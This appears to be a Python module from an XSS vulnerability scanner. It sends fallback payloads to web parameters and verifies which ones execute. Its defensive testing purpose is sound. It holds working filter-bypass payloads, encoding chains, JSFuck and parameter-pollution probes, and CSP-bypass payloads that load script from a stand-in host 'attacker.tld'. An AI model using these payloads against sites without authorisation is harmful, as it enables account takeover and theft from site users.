# -*- coding: utf-8 -*-
"""L1 parameter fallbacks for the async scanner (Phase 275).

Mirrors the sync scanner's bounded Phase 262-268 fallback family so the
``--async`` engine reaches the same XSSMaze classes as the sync engine:

* quote-free JS stamp retry (JS string contexts)
* encoded-reflection decode stacks (fullwidth NFKC, triple URL, HTML entity,
  Base64/URL, double URL, double Base64)
* unterminated-tag and bare event-attribute fallbacks (single-pass filters)
* CSP ``*`` / ``'self'`` external-script inclusion
* fixed-shape filter-bypass payloads (case/quote/paren/comment filters)
* JSONP danger-call callbacks on JavaScript MIME responses
* HPP first-wins (duplicate entry-URL parameter, payload first, clean last)
* 10-digit prefix window shift and letter-stripped JSFuck fallback

Every candidate still goes through the shared ``verify_semantic`` +
``payload_survived`` gates and the non-HTML suppression rule; a bounded set
of probes per parameter keeps the async budget predictable.
"""
from __future__ import annotations

import asyncio
import base64
import secrets
import urllib.parse
from urllib.parse import parse_qsl, urlparse, urlsplit, urlunsplit
from typing import AsyncIterator

from .scanner import (
    Finding, Scanner, _ENCODED_REFLECTION_CONTEXTS, _EVENT_ATTR_FALLBACKS,
    _QUOTE_FREE_JS_FALLBACKS, _UNTERMINATED_TAG_PAYLOADS,
    _fullwidth_markup, _letter_free_alert_js,
)
from .findings import EVIDENCE_MODEL
from . import verifier
from . import csp as csp_mod
from . import context as ctx
from .budget import BudgetExhausted, CircuitOpen
from .async_scanner_common import (
    _body_kwargs, _non_html_grade, _non_html_reflection_suppressed, _read_text,
)

_CSP_EXT_CONTEXTS = (
    "html_element", "url_href", "html_attribute_dq",
    "html_attribute_sq", "html_attribute_noquote", "meta_refresh",
)


class AsyncParamFallbackMixin:
    """Phase 275: async parity for sync L1 fallback probes."""

    async def _fallback_send(self, session, url, method, send_params,
                             send_data):
        """Send one fallback request; return ``(text, headers)`` or
        ``(None, {})`` on a transport-level error.  Budget/circuit stops
        propagate so the caller's outer graceful-stop logic still works."""
        try:
            async with self._semaphore:
                await self._throttle(url)
                async with session.request(
                    method, url, params=send_params or None,
                    headers=self._req_headers(self.headers),
                    proxy=self._next_proxy(),
                    **_body_kwargs(send_data),
                ) as resp:
                    text = await _read_text(resp)
                    headers = dict(getattr(resp, "headers", None) or {})
                    self.requests_made += 1
                    self._record_status(getattr(resp, "status", 200))
            return text, headers
        except (BudgetExhausted, CircuitOpen):
            raise
        except Exception:
            return None, {}

    async def _fallback_probe(self, session, url, method, param, params,
                              data, is_body, value):
        send_params, send_data = self._probe_kv(
            params, data, param, value, is_body)
        send_params, send_data = self._drop_skip_params(
            send_params, send_data)
        return await self._fallback_send(
            session, url, method, send_params, send_data)

    def _fallback_finding(self, url, method, param, is_body, context,
                          payload, token, text, headers, transform,
                          detail=None):
        if _non_html_reflection_suppressed(headers, context):
            return None
        idx = text.find(token)
        severity, confidence = _non_html_grade(headers)
        return Finding(
            url=url, method=method, param=param,
            context=context,
            payload=payload,
            severity=severity,
            evidence=text[max(0, idx - 30):idx + len(token) + 30],
            type="reflected",
            confidence=confidence,
            transform=list(transform),
            param_in="body" if is_body else "query",
            evidence_class=EVIDENCE_MODEL,
            detail=detail or "",
        )

    async def _fallback_quote_free_js(self, session, url, method, param,
                                      params, data, is_body, context):
        fallbacks = _QUOTE_FREE_JS_FALLBACKS.get(context)
        if not fallbacks:
            return None
        for payload in fallbacks:
            token = "xssv_" + secrets.token_hex(4)
            variant = verifier.mark(payload, token, style="regex")
            if token not in variant:
                continue
            text, headers = await self._fallback_probe(
                session, url, method, param, params, data, is_body, variant)
            if not text or token not in text:
                continue
            v = await asyncio.to_thread(
                verifier.verify_semantic, text, token,
                response_headers=headers)
            if not v.get("confirmed"):
                continue
            if not verifier.payload_survived(text, variant):
                continue
            return self._fallback_finding(
                url, method, param, is_body, context, variant, token,
                text, headers, ["quote_free_stamp"])
        return None

    async def _fallback_encoded_reflection(self, session, url, method,
                                           param, params, data, is_body,
                                           context, chains=None):
        for chain_name in (chains or (
                "fullwidth_angles", "fullwidth_markup", "triple_url_encode",
                "html_entity_selective", "b64_url_encode", "b64_encode",
                "double_url_encode", "b64x2_encode")):
            token = "xssv_" + secrets.token_hex(4)
            marked = verifier.mark("<svg onload=alert(1)>", token)
            if token not in marked:
                continue
            if chain_name == "fullwidth_angles":
                variant = marked.replace("<", "\uff1c").replace(">", "\uff1e")
            elif chain_name == "fullwidth_markup":
                variant = _fullwidth_markup(marked)
            elif chain_name == "triple_url_encode":
                variant = urllib.parse.quote(
                    urllib.parse.quote(
                        urllib.parse.quote(marked, safe=""), safe=""),
                    safe="")
            elif chain_name == "html_entity_selective":
                variant = (marked.replace("&", "&amp;")
                           .replace("<", "&lt;").replace(">", "&gt;")
                           .replace('"', "&quot;").replace("'", "&#39;"))
            elif chain_name == "b64_url_encode":
                one = urllib.parse.quote(marked, safe="")
                variant = base64.b64encode(
                    one.encode("utf-8")).decode("ascii")
            elif chain_name == "double_url_encode":
                variant = urllib.parse.quote(
                    urllib.parse.quote(marked, safe=""), safe="")
            elif chain_name == "b64x2_encode":
                one = base64.b64encode(marked.encode("utf-8")).decode("ascii")
                variant = base64.b64encode(
                    one.encode("utf-8")).decode("ascii")
            else:
                variant = base64.b64encode(
                    marked.encode("utf-8")).decode("ascii")
            text, headers = await self._fallback_probe(
                session, url, method, param, params, data, is_body, variant)
            if not text or token not in text:
                continue
            v = await asyncio.to_thread(
                verifier.verify_semantic, text, token,
                response_headers=headers)
            if not v.get("confirmed"):
                continue
            if not verifier.payload_survived(text, variant):
                continue
            return self._fallback_finding(
                url, method, param, is_body, context, variant, token,
                text, headers, [chain_name])
        return None

    async def _fallback_unterminated_tag(self, session, url, method, param,
                                         params, data, is_body, context):
        for template in _UNTERMINATED_TAG_PAYLOADS:
            token = "xssv_" + secrets.token_hex(4)
            variant = verifier.mark(template, token)
            if token not in variant:
                continue
            text, headers = await self._fallback_probe(
                session, url, method, param, params, data, is_body, variant)
            if not text or token not in text:
                continue
            v = await asyncio.to_thread(
                verifier.verify_semantic, text, token,
                response_headers=headers)
            if not v.get("confirmed"):
                continue
            if not verifier.payload_survived(text, variant):
                continue
            return self._fallback_finding(
                url, method, param, is_body, context, variant, token,
                text, headers, ["unterminated_tag"])
        return None

    async def _fallback_event_attr(self, session, url, method, param,
                                   params, data, is_body, context):
        for template, expected_template in _EVENT_ATTR_FALLBACKS:
            token = "xssv_" + secrets.token_hex(4)
            marked = verifier.mark(template, token)
            expected = (verifier.mark(expected_template, token)
                        if expected_template else marked)
            if token not in marked or token not in expected:
                continue
            text, headers = await self._fallback_probe(
                session, url, method, param, params, data, is_body, marked)
            if not text or token not in text:
                continue
            v = await asyncio.to_thread(
                verifier.verify_semantic, text, token,
                response_headers=headers)
            if not v.get("confirmed"):
                continue
            survived = verifier.payload_survived(text, marked)
            transforms = []
            if (not survived and expected != marked
                    and verifier.payload_survived(text, expected)):
                survived = True
                transforms = ["denylist_rejoin"]
            if not survived:
                continue
            return self._fallback_finding(
                url, method, param, is_body, context, marked, token,
                text, headers, transforms)
        return None

    async def _fallback_filter_bypass(self, session, url, method, param,
                                      params, data, is_body, context):
        cases = Scanner._FILTER_BYPASS_CASES.get(context) or ()
        for label, tmpl, expected_tmpl, mode in cases:
            token = "xssv_" + secrets.token_hex(4)
            if mode == "upper_token":
                token = "XSSV_" + secrets.token_hex(4).upper()
                variant = tmpl.replace("{TU}", token).replace("{T}", token)
                expected = variant
            elif mode == "swapcase":
                variant = (tmpl.replace("{TU}", token.upper())
                           .replace("{T}", token))
                expected = variant.swapcase()
            else:
                variant = tmpl.replace("{T}", token)
                expected = (variant if expected_tmpl is None
                            else expected_tmpl.replace("{T}", token))
            if not variant:
                continue
            text, headers = await self._fallback_probe(
                session, url, method, param, params, data, is_body, variant)
            if not text or token not in text:
                continue
            v = await asyncio.to_thread(
                verifier.verify_semantic, text, token,
                response_headers=headers)
            if not v.get("confirmed"):
                continue
            if not verifier.payload_survived(text, expected):
                continue
            return self._fallback_finding(
                url, method, param, is_body,
                v.get("context") or context, variant, token,
                text, headers, [label])
        return None

    async def _fallback_csp_external_script(self, session, url, method,
                                            param, params, data, is_body,
                                            context):
        token = "xssv_" + secrets.token_hex(4)
        if context == "html_element":
            variants = (
                ("csp_external_script_wildcard",
                 f"<script src=//attacker.tld/{token}.js></script>"),
                ("csp_self_external_script",
                 f"<script src=/{token}.js></script>"),
            )
        else:
            variants = (
                ("csp_self_attr_dq_breakout",
                 f'"><script src="/{token}.js"></script>'),
                ("csp_self_attr_sq_breakout",
                 f"'><script src='/{token}.js'></script>"),
                ("csp_wildcard_attr_dq_breakout",
                 f'"><script src=//attacker.tld/{token}.js></script>'),
                ("csp_wildcard_attr_sq_breakout",
                 f"'><script src=//attacker.tld/{token}.js></script>"),
            )
        for label, variant in variants:
            text, headers = await self._fallback_probe(
                session, url, method, param, params, data, is_body, variant)
            if not text or token not in text:
                continue
            v = await asyncio.to_thread(
                verifier.verify_semantic, text, token,
                response_headers=headers, response_url=url)
            if (not v.get("confirmed")
                    or v.get("context") != "external_script"):
                continue
            if not verifier.payload_survived(text, variant):
                continue
            return self._fallback_finding(
                url, method, param, is_body, "external_script", variant,
                token, text, headers, [label])
        return None

    async def _fallback_js_mime_jsonp(self, session, url, method, param,
                                      params, data, is_body):
        for label, tmpl in (
            ("jsonp_tagged_alert", "alert`{T}`//"),
            ("jsonp_paren_alert", "alert('{T}')//"),
        ):
            token = "xssv_" + secrets.token_hex(4)
            variant = tmpl.replace("{T}", token)
            text, headers = await self._fallback_probe(
                session, url, method, param, params, data, is_body, variant)
            if not text or token not in text:
                continue
            v = await asyncio.to_thread(
                verifier.verify_semantic, text, token,
                response_headers=headers)
            if not v.get("confirmed") or v.get("context") != "js_response":
                continue
            if not verifier.payload_survived(text, variant):
                continue
            return self._fallback_finding(
                url, method, param, is_body, "js_response", variant, token,
                text, headers, [label])
        return None

    async def _fallback_hpp_first_wins(self, session, url, method, param,
                                       params, data, is_body, cands,
                                       context):
        if is_body or self.json_body is not None:
            return None
        orig_pairs = getattr(self, "_entry_url_pairs", None)
        if orig_pairs is None:
            orig_pairs = parse_qsl(
                urlparse(url).query, keep_blank_values=True)
        orig_pairs = list(orig_pairs)
        if sum(1 for k, _ in orig_pairs if k == param) < 2:
            return None
        tried = getattr(self, "_hpp_fw_tried", None)
        if tried is None:
            tried = set()
            self._hpp_fw_tried = tried
        key = (url, param)
        if key in tried:
            return None
        tried.add(key)
        parts = urlsplit(url)
        send_url = urlunsplit(
            (parts.scheme, parts.netloc, parts.path, "", parts.fragment))
        attempts = 0
        for cand in cands:
            if attempts >= 2:
                break
            payload = cand.get("payload") if isinstance(cand, dict) else cand
            if not payload:
                continue
            token = "xssv_" + secrets.token_hex(4)
            marked = verifier.mark(payload, token)
            if marked == payload:
                continue
            attempts += 1
            pairs = []
            injected = False
            for k, v in orig_pairs:
                if k == param:
                    if not injected:
                        pairs.append((k, marked))
                        injected = True
                    else:
                        pairs.append((k, "a"))
                else:
                    pairs.append((k, v))
            text, headers = await self._fallback_send(
                session, send_url, method, pairs, data)
            if not text or token not in text:
                continue
            v = await asyncio.to_thread(
                verifier.verify_semantic, text, token,
                response_headers=headers)
            if not v.get("confirmed"):
                continue
            if not verifier.payload_survived(text, marked):
                continue
            return self._fallback_finding(
                url, method, param, is_body,
                v.get("context") or context, marked, token,
                text, headers, ["hpp_first_wins"])
        return None

    async def _fallback_prefix_window(self, session, url, method, param,
                                      params, data, is_body, context):
        token = "xssv_" + secrets.token_hex(4)
        variant = "0000000000<script>alert('" + token + "')</script>"
        text, headers = await self._fallback_probe(
            session, url, method, param, params, data, is_body, variant)
        if not text or token not in text:
            return None
        v = await asyncio.to_thread(
            verifier.verify_semantic, text, token,
            response_headers=headers)
        if not v.get("confirmed"):
            return None
        if not verifier.payload_survived(text, variant):
            return None
        return self._fallback_finding(
            url, method, param, is_body, context, variant, token,
            text, headers, ["digit_prefix_window"])

    async def _fallback_letter_stripped_js(self, session, url, method,
                                           param, params, data, is_body):
        token = str(secrets.randbelow(900000000) + 100000000)
        text, headers = await self._fallback_probe(
            session, url, method, param, params, data, is_body, token)
        if not text or token not in text:
            return None
        try:
            sel = await asyncio.to_thread(ctx.analyze_all, text, token)
        except Exception:
            return None
        if sel.get("context") != "script_block":
            return None
        variant = _letter_free_alert_js(token)
        text, headers = await self._fallback_probe(
            session, url, method, param, params, data, is_body, variant)
        if not text or token not in text:
            return None
        v = await asyncio.to_thread(
            verifier.verify_semantic, text, token,
            response_headers=headers)
        if not v.get("confirmed"):
            return None
        if not verifier.payload_survived(text, variant):
            return None
        return self._fallback_finding(
            url, method, param, is_body,
            v.get("context") or "script_block", variant, token,
            text, headers, ["letter_stripped_jsfuck"])

    async def _run_l1_fallbacks_async(self, session, url, method, param,
                                      params, data, is_body, context,
                                      marker, marker_escaped, probe_text,
                                      probe_headers, confirmed, cands
                                      ) -> AsyncIterator[Finding]:
        """Run the bounded sync-parity fallback chain for a reflected param."""
        if confirmed:
            return
        csp_hdr = ""
        try:
            csp_hdr = (probe_headers.get("Content-Security-Policy")
                       or probe_headers.get("content-security-policy") or "")
        except Exception:
            csp_hdr = ""
        csp_strict = bool(csp_hdr) and csp_mod.is_strict_inline(csp_hdr)
        ctype = ""
        try:
            ctype = (probe_headers.get("Content-Type")
                     or probe_headers.get("content-type") or "").lower()
        except Exception:
            ctype = ""
        if "javascript" in ctype or "ecmascript" in ctype:
            f = await self._fallback_js_mime_jsonp(
                session, url, method, param, params, data, is_body)
            if f is not None:
                yield f
                return
        if not marker_escaped and not csp_strict:
            f = await self._fallback_quote_free_js(
                session, url, method, param, params, data, is_body, context)
            if f is not None:
                yield f
                return
        if not csp_strict and context in _ENCODED_REFLECTION_CONTEXTS:
            chains = ("fullwidth_angles",) if marker_escaped else None
            f = await self._fallback_encoded_reflection(
                session, url, method, param, params, data, is_body,
                context, chains=chains)
            if f is not None:
                yield f
                return
        if (not marker_escaped and not csp_strict
                and context == "html_element"):
            f = await self._fallback_unterminated_tag(
                session, url, method, param, params, data, is_body, context)
            if f is not None:
                yield f
                return
        if not csp_strict and context == "html_element":
            text = probe_text or ""
            idx = text.find(marker)
            in_tag = (
                idx >= 0
                and text.rfind("<", 0, idx) > text.rfind(">", 0, idx)
            )
            if in_tag:
                f = await self._fallback_event_attr(
                    session, url, method, param, params, data, is_body,
                    context)
                if f is not None:
                    yield f
                    return
        if csp_hdr and context in _CSP_EXT_CONTEXTS:
            f = await self._fallback_csp_external_script(
                session, url, method, param, params, data, is_body, context)
            if f is not None:
                yield f
                return
        if not marker_escaped and not csp_strict:
            f = await self._fallback_filter_bypass(
                session, url, method, param, params, data, is_body, context)
            if f is not None:
                yield f
                return
        if not marker_escaped and not csp_strict and not is_body:
            f = await self._fallback_hpp_first_wins(
                session, url, method, param, params, data, is_body,
                cands, context)
            if f is not None:
                yield f
